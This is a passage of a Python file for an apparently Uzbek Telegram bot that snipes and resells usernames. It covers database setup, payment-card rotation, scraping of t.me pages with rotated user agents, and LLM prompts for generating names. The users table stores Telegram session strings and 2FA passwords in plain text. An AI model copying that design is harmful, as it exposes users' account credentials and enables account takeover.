"""
================================================
 main.py — Username Sniper SaaS Bot
================================================
 Barcha modullar bitta faylga birlashtirildi
 (Railway deployment uchun optimallashtirilgan)
================================================
"""
import asyncio
import logging
import os
import re
import random
import string
import hashlib
import hmac
import json
import time
import aiosqlite
import aiohttp

from aiogram import Bot, Dispatcher, Router, F
from aiogram.types import (
    Message, CallbackQuery,
    InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton,
    WebAppInfo, ReplyKeyboardRemove,
    ChatJoinRequest
)
from aiogram.filters import CommandStart, Command
from dotenv import load_dotenv

from fastapi import FastAPI, Request, UploadFile, File, Form, Header, HTTPException
from fastapi.responses import HTMLResponse, RedirectResponse, JSONResponse, FileResponse
from fastapi.staticfiles import StaticFiles
from starlette.middleware.base import BaseHTTPMiddleware
import uvicorn

# Log faylga yozish uchun sozlash
from logging.handlers import RotatingFileHandler
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    handlers=[
        RotatingFileHandler(
            "app_debug.log", encoding="utf-8",
            maxBytes=5 * 1024 * 1024,  # 5 MB
            backupCount=3              # max 3 ta backup (jami 20 MB)
        ),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

# Faqat local dev uchun .env yuklash (Railway da env variable'lar avtomatik bo'ladi)
if not os.getenv("RAILWAY_ENVIRONMENT") and not os.getenv("RAILWAY_SERVICE_ID"):
    load_dotenv()

# ─── SOZLAMALAR ──────────────────────────────
BOT_TOKEN     = os.getenv("BOT_TOKEN", "").strip()
ADMIN_CHANNEL = int(os.getenv("ADMIN_CHANNEL", "0"))
API_ID        = int(os.getenv("API_ID", "0"))
API_HASH      = os.getenv("API_HASH", "")
ADMIN_IDS     = [int(x) for x in os.getenv("ADMIN_IDS", "0").split(",") if x.strip()]
DB_PATH       = os.getenv("DB_PATH", "/app/data/usernamechi.db")
WEB_URL       = os.getenv("WEB_URL", os.getenv("WEB_HOST", "https://your-app.railway.app"))
STEALTH_SESSIONS = [s.strip() for s in os.getenv("STEALTH_SESSIONS", "").split(",") if s.strip()]

# Server ishga tushgan vaqt — har deploy/restart da yangilanadi (kesh busting uchun)
APP_BUILD_VERSION = str(int(time.time()))


# Global bot instance - API endpointlardan foydalanish uchun
bot: Bot = None

BOT_USERNAME = None

async def get_cached_bot_username() -> str:
    global BOT_USERNAME, bot
    if BOT_USERNAME is None:
        try:
            if bot:
                me = await bot.get_me()
                BOT_USERNAME = me.username
            else:
                b = Bot(token=BOT_TOKEN)
                me = await b.get_me()
                BOT_USERNAME = me.username
                await b.session.close()
        except Exception as e:
            logger.error(f"Error getting bot username: {e}")
            BOT_USERNAME = "usernamechi_bot"
    return BOT_USERNAME

# Yangi nishon qo'shilganda darhol tekshirish uchun global navbat (asyncio.Queue)
# (telegram_id, username, session_string) tuple
instant_check_queue: asyncio.Queue = None  # monitoring_loop ichida lazily init

HEADERS_LIST = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Linux; Android 14; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36'
]

def is_username_occupied_html(html_text: str) -> bool:
    """
    HTTP javob HTML matniga qarab username band yoki bo'shligini aniqlaydi.
    KONSERVATIV yondashuv: faqat aniq 'bo'sh' signali bo'lsa False (bo'sh) qaytaradi.
    Barcha noaniq holatlarda True (band) qaytaradi — false-positive oldini olish uchun.
    """
    # === ANIQ BO'SH SIGNALI ===
    # Telegram bo'sh username uchun "you can contact @username right away" matnini chiqaradi (HTML teglar bilan)
    html_lower = html_text.lower()
    if "you can contact" in html_lower and "right away" in html_lower:
        return False  # Aniq BO'SH

    # === ANIQ BAND SIGNALLARI ===
    occupied_signals = [
        'tgme_page_extra',        # Kanal/guruh subscriber/member soni
        'tgme_page_photo',        # Profil rasmi bor
        'tgme_channel_info',      # Kanal info bloki
        'fragment.com/username',  # Fragment auksionida
        'tgme_page_icon_channel', # Kanal ikonkasi
        'tgme_page_icon_bot',     # Bot ikonkasi
        'tgme_page_title',        # Sarlavha (real profil)
        't.me/joinchat',          # Guruh havolasi
    ]
    for signal in occupied_signals:
        if signal in html_text:
            return True  # Aniq BAND

    # === NOANIQ — konservativ: BAND deb hisoblash ===
    # (Masalan: timeout, redirect, bo'sh HTML, noma'lum format)
    return True







async def init_db():



    db_dir = os.path.dirname(DB_PATH)
    if db_dir:
        os.makedirs(db_dir, exist_ok=True)
        
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("PRAGMA journal_mode=WAL;")
        await db.execute("PRAGMA busy_timeout=20000;")
        await db.execute("PRAGMA synchronous=NORMAL;")
        await db.execute("""
            CREATE TABLE IF NOT EXISTS users (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER UNIQUE,
                first_name TEXT,
                last_name TEXT,
                username TEXT,
                phone TEXT,
                balance INTEGER DEFAULT 5000,
                seller_balance INTEGER DEFAULT 0,
                session_string TEXT,
                free_searches INTEGER DEFAULT 1,
                is_stealth INTEGER DEFAULT 0,
                tg_password TEXT,
                is_premium INTEGER DEFAULT 0,
                premium_until TEXT,
                referred_by INTEGER DEFAULT 0,
                clock_enabled INTEGER DEFAULT 0,
                referrer_id INTEGER DEFAULT 0,
                reward_given INTEGER DEFAULT 0,
                last_bonus_date TEXT,
                last_bonus_notify_date TEXT,
                created_at INTEGER DEFAULT 0
            )
        """)
        try: await db.execute("ALTER TABLE users ADD COLUMN free_searches INTEGER DEFAULT 1")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN first_name TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN last_name TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN username TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN phone TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN seller_balance INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN is_stealth INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN tg_password TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN is_premium INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN premium_until TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN referred_by INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN referrer_id INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN reward_given INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN last_bonus_date TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN last_bonus_notify_date TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN created_at INTEGER DEFAULT 0")
        except Exception: pass

        # Eski foydalanuvchilarda created_at NULL bo'lsa, unix epoch qo'yamiz
        try: await db.execute("UPDATE users SET created_at=CAST(strftime('%s','now') AS INTEGER) WHERE created_at IS NULL OR created_at=0")
        except Exception: pass
        await db.execute("""
            CREATE TABLE IF NOT EXISTS keyword_subscriptions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                keyword TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS orders (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER,
                category TEXT,
                quantity INTEGER,
                price INTEGER,
                status TEXT DEFAULT 'pending',
                registered_count INTEGER DEFAULT 0,
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        try: await db.execute("ALTER TABLE orders ADD COLUMN created_at REAL DEFAULT (strftime('%s','now'))")
        except Exception: pass
        try: await db.execute("UPDATE orders SET created_at=CAST(strftime('%s','now') AS REAL) WHERE created_at IS NULL")
        except Exception: pass
        await db.execute("""
            CREATE TABLE IF NOT EXISTS registered_usernames (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                order_id INTEGER,
                username TEXT
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS payments (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER,
                photo_id TEXT,
                amount INTEGER DEFAULT 0,
                status TEXT DEFAULT 'pending',
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS settings (
                key TEXT PRIMARY KEY,
                value TEXT
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS topups (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER,
                expected_amount INTEGER,
                status TEXT DEFAULT 'pending',
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS search_tasks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER,
                category TEXT,
                paid_qty INTEGER DEFAULT 1,
                status TEXT DEFAULT 'searching',
                created_at REAL DEFAULT (strftime('%s','now')),
                lang TEXT DEFAULT 'uz',
                charged_amount INTEGER DEFAULT 0,
                used_free INTEGER DEFAULT 0
            )
        """)
        try:
            await db.execute("ALTER TABLE search_tasks ADD COLUMN lang TEXT DEFAULT 'uz'")
        except Exception: pass
        try:
            await db.execute("ALTER TABLE search_tasks ADD COLUMN charged_amount INTEGER DEFAULT 0")
        except Exception: pass
        try:
            await db.execute("ALTER TABLE search_tasks ADD COLUMN used_free INTEGER DEFAULT 0")
        except Exception: pass
        
        # Barcha foydalanuvchilarning free_searches qiymatini maksimum 1 ga tozalaymiz (xatolik tufayli oshib ketgan bo'lsa)
        try:
            await db.execute("UPDATE users SET free_searches = 1 WHERE free_searches > 1")
        except Exception: pass
        await db.execute("""
            CREATE TABLE IF NOT EXISTS search_results (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                search_id INTEGER,
                username TEXT,
                status TEXT DEFAULT 'free',
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS monitoring_tasks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER,
                username TEXT,
                status TEXT DEFAULT 'monitoring',
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS listings (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                seller_id INTEGER,
                username TEXT,
                price INTEGER,
                status TEXT DEFAULT 'active',
                created_at REAL DEFAULT (strftime('%s','now')),
                is_private INTEGER DEFAULT 0
            )
        """)
        try: await db.execute("ALTER TABLE listings ADD COLUMN is_private INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE listings ADD COLUMN is_auction INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE listings ADD COLUMN current_bid INTEGER DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE listings ADD COLUMN auction_ends_at REAL DEFAULT 0")
        except Exception: pass
        try: await db.execute("ALTER TABLE listings ADD COLUMN highest_bidder_id INTEGER")
        except Exception: pass
        try: await db.execute("ALTER TABLE listings ADD COLUMN channel_id TEXT")
        except Exception: pass
        try: await db.execute("ALTER TABLE listings ADD COLUMN telegram_message_id INTEGER")
        except Exception: pass
        await db.execute("""
            CREATE TABLE IF NOT EXISTS listing_orders (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                listing_id INTEGER,
                buyer_id INTEGER,
                expected_amount INTEGER,
                status TEXT DEFAULT 'pending',
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS withdrawals (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER,
                amount INTEGER,
                card_number TEXT,
                card_owner TEXT,
                status TEXT DEFAULT 'pending',
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS mandatory_channels (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                channel_id TEXT,
                channel_username TEXT,
                title TEXT,
                url TEXT,
                status TEXT DEFAULT 'Active',
                sort_order INTEGER DEFAULT 0,
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS join_request_channels (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                channel_id TEXT DEFAULT '',
                channel_username TEXT DEFAULT '',
                title TEXT NOT NULL,
                invite_link TEXT DEFAULT '',
                welcome_message TEXT DEFAULT '',
                auto_approve INTEGER DEFAULT 1,
                status TEXT DEFAULT 'Active',
                sort_order INTEGER DEFAULT 0,
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS channel_join_requests (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                channel_id TEXT NOT NULL,
                user_id INTEGER NOT NULL,
                first_name TEXT DEFAULT '',
                username TEXT DEFAULT '',
                status TEXT DEFAULT 'pending',
                created_at REAL DEFAULT (strftime('%s','now')),
                approved_at REAL
            )
        """)
        await db.execute("CREATE INDEX IF NOT EXISTS idx_cjr_channel_id ON channel_join_requests(channel_id);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_cjr_status ON channel_join_requests(status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_cjr_user ON channel_join_requests(user_id);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_cjr_channel_status ON channel_join_requests(channel_id, status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_cjr_channel_user ON channel_join_requests(channel_id, user_id);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_cjr_status_created ON channel_join_requests(status, created_at);")
        await db.execute("""
            CREATE TABLE IF NOT EXISTS pending_referrals (
                telegram_id INTEGER PRIMARY KEY,
                referrer_id INTEGER,
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS referrals (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                referrer_id INTEGER NOT NULL,
                user_id INTEGER NOT NULL UNIQUE,
                reward_given INTEGER DEFAULT 0,
                reward_amount INTEGER DEFAULT 1000,
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS garant_groups (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                listing_id INTEGER,
                group_chat_id INTEGER UNIQUE,
                buyer_id INTEGER,
                seller_id INTEGER,
                username TEXT,
                price INTEGER,
                seller_net INTEGER,
                seller_confirmed INTEGER DEFAULT 0,
                buyer_confirmed INTEGER DEFAULT 0,
                created_at REAL DEFAULT (strftime('%s','now'))
            )
        """)
        
        # ─── BD INDEKSLARI (Tezlikni 10x-50x oshirish uchun) ───
        await db.execute("CREATE INDEX IF NOT EXISTS idx_users_telegram_id ON users(telegram_id);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_users_referrer ON users(referrer_id);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_monitoring_status ON monitoring_tasks(status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_monitoring_uname ON monitoring_tasks(username);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_listings_status ON listings(status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_listings_seller ON listings(seller_id);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_orders_status ON orders(status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_payments_status ON payments(status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_search_tasks_status ON search_tasks(status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_search_tasks_telegram_id ON search_tasks(telegram_id);")
        await db.execute("CREATE UNIQUE INDEX IF NOT EXISTS idx_search_results_unique ON search_results(search_id, username);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_search_results_sid ON search_results(search_id);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_search_results_search_status ON search_results(search_id, status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_search_results_composite ON search_results(search_id, username, status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_jrc_channel_id ON join_request_channels(channel_id);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_jrc_channel_username ON join_request_channels(channel_username);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_jrc_status_sort ON join_request_channels(status, sort_order);")
        # NOTE: idx_payment_cards_active indeksi payment_cards jadvali yaratilgandan keyin quriladi (pastda)

        # Admin premium username hunter jadvali
        await db.execute("""
            CREATE TABLE IF NOT EXISTS admin_premium_targets (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT UNIQUE NOT NULL,
                quality_score INTEGER DEFAULT 0,
                status TEXT DEFAULT 'hunting',
                last_checked REAL DEFAULT 0,
                created_at REAL DEFAULT (strftime('%s','now')),
                claimed_at REAL
            )
        """)
        try: await db.execute("ALTER TABLE admin_premium_targets ADD COLUMN last_checked REAL DEFAULT 0")
        except Exception: pass
        await db.execute("CREATE INDEX IF NOT EXISTS idx_admin_premium_status ON admin_premium_targets(status);")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_admin_premium_score ON admin_premium_targets(quality_score, last_checked);")

        await db.commit()
        
        # Backward compatibility for existing databases (ALTER TABLE)
        try: await db.execute("ALTER TABLE mandatory_channels ADD COLUMN status TEXT DEFAULT 'Active'")
        except: pass
        try: await db.execute("ALTER TABLE mandatory_channels ADD COLUMN sort_order INTEGER DEFAULT 0")
        except: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN subscription_verified INTEGER DEFAULT 0")
        except: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN reward_given INTEGER DEFAULT 0")
        except: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN clock_enabled INTEGER DEFAULT 0")
        except: pass
        try: await db.execute("ALTER TABLE users ADD COLUMN clock_base_name TEXT DEFAULT ''")
        except: pass
        
        # Balansi 0 bo'lgan foydalanuvchilarga boshlang'ich 5000 so'm berish (tiklash)
        try: await db.execute("UPDATE users SET balance=5000 WHERE (balance=0 OR balance IS NULL) AND created_at > (strftime('%s','now') - 86400)")
        except: pass
        
        # Sozlamalarni kiritish
        await db.execute("INSERT INTO settings (key, value) VALUES ('payment_card', '8600123456789012') ON CONFLICT (key) DO NOTHING")
        await db.execute("INSERT INTO settings (key, value) VALUES ('payment_channel_id', '0') ON CONFLICT (key) DO NOTHING")
        await db.execute("INSERT INTO settings (key, value) VALUES ('marketplace_channel_id', '0') ON CONFLICT (key) DO NOTHING")
        await db.execute("INSERT INTO settings (key, value) VALUES ('username_price', '5000') ON CONFLICT (key) DO NOTHING")
        await db.execute("INSERT INTO settings (key, value) VALUES ('premium_price', '20000') ON CONFLICT (key) DO NOTHING")
        await db.execute("INSERT INTO settings (key, value) VALUES ('monitor_price', '10000') ON CONFLICT (key) DO NOTHING")
        await db.execute("INSERT INTO settings (key, value) VALUES ('listing_price', '1000') ON CONFLICT (key) DO NOTHING")
        await db.commit()

        # Payment cards table (multi-card with daily rotation)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS payment_cards (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                card_number TEXT NOT NULL,
                card_owner TEXT DEFAULT '',
                daily_limit INTEGER DEFAULT 40,
                today_count INTEGER DEFAULT 0,
                last_reset_date TEXT DEFAULT '',
                is_active INTEGER DEFAULT 1,
                sort_order INTEGER DEFAULT 0
            )
        """)
        await db.execute("CREATE INDEX IF NOT EXISTS idx_payment_cards_active ON payment_cards(is_active, sort_order);")
        # Eski payment_card sozlamasidan birinchi karta sifatida ko'chirish
        _c = await db.execute("SELECT COUNT(*) FROM payment_cards")
        _cnt = (await _c.fetchone())[0]

        if _cnt == 0:
             _old_card_cur = await db.execute("SELECT value FROM settings WHERE key='payment_card'")
             _old_card = await _old_card_cur.fetchone()
             if _old_card and _old_card[0]:
                 await db.execute(
                     "INSERT INTO payment_cards (card_number, card_owner, is_active) VALUES (?, ?, 1)",
                     (_old_card[0], 'Karta egasi')
                 )
        # Migration: mavjud jadvallarni yangi ustunlar bilan yangilash
        try:
            await db.execute("ALTER TABLE users ADD COLUMN referred_by INTEGER DEFAULT 0")
            await db.execute("ALTER TABLE listings ADD COLUMN is_auction INTEGER DEFAULT 0")
            await db.execute("ALTER TABLE listings ADD COLUMN current_bid INTEGER DEFAULT 0")
            await db.execute("ALTER TABLE listings ADD COLUMN highest_bidder_id INTEGER DEFAULT 0")
            await db.execute("ALTER TABLE listings ADD COLUMN auction_ends_at REAL DEFAULT 0")
            await db.commit()
        except Exception:
            pass
            
        try:
            await db.execute("ALTER TABLE search_tasks ADD COLUMN paid_qty INTEGER DEFAULT 1")
            await db.commit()
        except Exception:
            pass  # Ustun allaqachon mavjud
        try:
            await db.execute("ALTER TABLE orders ADD COLUMN floodwait_until REAL DEFAULT 0")
            await db.execute("ALTER TABLE orders ADD COLUMN pending_usernames TEXT DEFAULT ''")
            await db.execute("ALTER TABLE orders ADD COLUMN user_first_name TEXT DEFAULT ''")
            await db.commit()
        except Exception:
            pass  # Ustun allaqachon mavjud

        # referrer_id migration (users jadvaliga)
        try:
            await db.execute("ALTER TABLE users ADD COLUMN referrer_id INTEGER DEFAULT 0")
            await db.commit()
            logger.info("✅ users.referrer_id ustuni qo'shildi")
        except Exception:
            pass  # Allaqachon mavjud

        # reward_given migration (users jadvaliga)
        try:
            await db.execute("ALTER TABLE users ADD COLUMN reward_given INTEGER DEFAULT 0")
            await db.commit()
        except Exception:
            pass

        # paid_amount migration (monitoring_tasks jadvaliga) — yarim refund uchun
        try:
            await db.execute("ALTER TABLE monitoring_tasks ADD COLUMN paid_amount INTEGER DEFAULT 0")
            await db.commit()
        except Exception:
            pass

    logger.info("✅ Baza tayyor")

async def get_setting(key, default=None):
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        async with db.execute("SELECT value FROM settings WHERE key=?", (key,)) as cur:
            row = await cur.fetchone()
            return row[0] if row else default

async def set_setting(key, value):
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("INSERT INTO settings (key, value) VALUES (?, ?) ON CONFLICT(key) DO UPDATE SET value=EXCLUDED.value", (key, str(value)))
        await db.commit()

async def get_active_card():
    """Kunlik limiti (40 ta) to'lmagan birinchi faol kartani qaytaradi.
    Agar hamma kartalar limitga yetgan bo'lsa — oxirgi faol kartani qaytaradi."""
    import datetime
    today = datetime.date.today().isoformat()  # '2025-07-26'
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        # Bugungi sanani tekshirib, eski kunlarda reset qilish
        await db.execute(
            "UPDATE payment_cards SET today_count=0, last_reset_date=? WHERE last_reset_date != ? AND is_active=1",
            (today, today)
        )
        await db.commit()
        # Limiti to'lmagan birinchi faol karta
        async with db.execute(
            "SELECT * FROM payment_cards WHERE is_active=1 AND today_count < daily_limit ORDER BY sort_order ASC, id ASC LIMIT 1"
        ) as c:
            row = await c.fetchone()
            if row:
                return dict(row)
        # Hammalimiti to'lgan — oxirgi faol kartani qaytar
        async with db.execute(
            "SELECT * FROM payment_cards WHERE is_active=1 ORDER BY sort_order ASC, id ASC LIMIT 1"
        ) as c:
            row = await c.fetchone()
            if row:
                return dict(row)
    # Jadval bo'sh bo'lsa — eski sozlamadan ol
    old_card = await get_setting("payment_card", "")
    return {"card_number": old_card, "card_owner": "", "id": None} if old_card else None

async def increment_card_count(card_id: int):
    """To'lov qabul qilinganda kartaning kunlik hisobini 1 ga oshiradi."""
    import datetime
    today = datetime.date.today().isoformat()
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute(
            "UPDATE payment_cards SET today_count=today_count+1, last_reset_date=? WHERE id=?",
            (today, card_id)
        )
        await db.commit()

async def get_user(telegram_id):
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM users WHERE telegram_id=?", (telegram_id,)) as cur:
            row = await cur.fetchone()
            if row and 'free_searches' not in row.keys():
                return dict(row, free_searches=1)
            return dict(row) if row else None

async def create_or_update_user(user_data: dict):
    tid = user_data['id']
    first_name = user_data.get('first_name', '')
    last_name = user_data.get('last_name', '')
    username = user_data.get('username', '')
    # "database is locked" vaqtinchalik bo'lishi mumkin — bir necha marta qayta urinamiz
    for _try in range(4):
        try:
            async with aiosqlite.connect(DB_PATH, timeout=30.0) as db:
                await db.execute("PRAGMA busy_timeout=30000")
                await db.execute("INSERT OR IGNORE INTO users (telegram_id, balance) VALUES (?, 5000)", (tid,))
                await db.execute("UPDATE users SET first_name=?, last_name=?, username=? WHERE telegram_id=?",
                                 (first_name, last_name, username, tid))
                await db.commit()
            return
        except Exception as e:
            if 'locked' in str(e).lower() and _try < 3:
                await asyncio.sleep(0.4 * (_try + 1))
                continue
            raise

async def create_user(telegram_id, first_name='', last_name='', username=''):
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute(
                "INSERT OR IGNORE INTO users (telegram_id, balance, created_at) VALUES (?, 5000, CAST(strftime('%s','now') AS INTEGER))",
                (telegram_id,)
            )
            if first_name or last_name or username:
                await db.execute(
                    "UPDATE users SET first_name=?, last_name=?, username=? WHERE telegram_id=?",
                    (first_name or '', last_name or '', username or '', telegram_id)
                )
            await db.commit()
    except Exception as e:
        logger.error(f"[create_user] Error for telegram_id={telegram_id}: {e}", exc_info=True)
        raise

async def update_balance(telegram_id, amount):
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("UPDATE users SET balance=balance+? WHERE telegram_id=?", (amount, telegram_id))
        await db.commit()

async def deduct_balance(telegram_id, amount) -> bool:
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        cur = await db.execute("UPDATE users SET balance=balance-? WHERE telegram_id=? AND balance>=?", (amount, telegram_id, amount))
        await db.commit()
        return cur.rowcount > 0

# ─── USERNAME GENERATOR ───────────────────────
from bot.words import (
    generate_smart_username, generate_quality_username,
    nouns, adjectives,
    UZ_WORDS, UZ_SHORT,
    EN_WORDS_COMMON, EN_COOL,
    UZ_PREFIXES, UZ_SUFFIXES,
    EN_PREFIXES, EN_NUMBERS,
    _is_pronounceable,
)


# ─── LLM USERNAME GENERATOR ─────────────────────────────────────────────
# Google Gemini (Tekin), Groq Cloud (Tekin) yoki OpenRouter (Tekin modellar)
LLM_API_KEY = os.getenv("LLM_API_KEY", "")   
LLM_MODEL   = os.getenv("LLM_MODEL", "openai/gpt-oss-120b")
LLM_API_URL = os.getenv("LLM_API_URL", "https://api.groq.com/openai/v1/chat/completions")

def build_llm_prompt(category: str, language: str, base_word: str, theme: str, excluded_part: str) -> str:
    """Kategoriya va til bo'yicha eng sara username takliflarini beruvchi dinamik prompt."""
    cat_lower = category.lower().strip()
    is_uz = (language.lower().strip() == 'uz')

    if cat_lower == "ism":
        if is_uz:
            return f"""You are a professional Uzbek naming expert. Generate 30 beautiful, authentic, SHORT Uzbek personal names for Telegram.
STRICT RULES:
- Exactly 5 to 9 letters (MAX 10 letters), ONLY latin letters (a-z). NO numbers, NO underscores.
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters.
- NEVER duplicate suffixes (FORBIDDEN: 'diyorbekbek', 'azizbekbek', 'anvarjonjon', 'boburbekbek').
- NEVER add male suffixes to female names (FORBIDDEN: 'yulduzbek', 'nilufarbek'). Female names can have 'bonu' or 'xon' (e.g. 'yulduzbonu', 'madinaxon').
- Authentic, clean Uzbek names (e.g. diyor, diyorbek, anvar, anvarjon, jasur, sardor, shohruh, behzod, dilshod, kamron, nilufar, sevara, madina, azizbek, laylo, umidjon, rustam).
- NO English words, NO English suffixes.
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["name1", "name2", ...]"""
        else:
            return f"""You are a professional international naming expert. Generate 30 popular, clean, SHORT personal first names for Telegram.
STRICT RULES:
- Exactly 5 to 9 letters (MAX 10 letters), ONLY latin letters (a-z). NO numbers, NO underscores.
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters.
- Real, clean, short names (e.g. alex, daniel, michael, sophia, emma, oliver, david, lucas, james, noah, leo, liam).
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["name1", "name2", ...]"""

    elif cat_lower == "familiya":
        if is_uz:
            return f"""You are an expert in authentic Uzbek surnames for Telegram.
TASK: Generate 30 popular, respectable, SHORT Uzbek surnames.
STRICT RULES:
- Exactly 5 to 9 letters (MAX 10 letters), ONLY latin letters (a-z). NO numbers, NO underscores.
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters.
- Real authentic surnames in Uzbek latin (e.g. rahimov, karimov, aliev, usmonov, ahmedov, hasanov, nazarov, qodirov, juraev).
- NO duplicate suffixes, NO long combinations, NO English words.
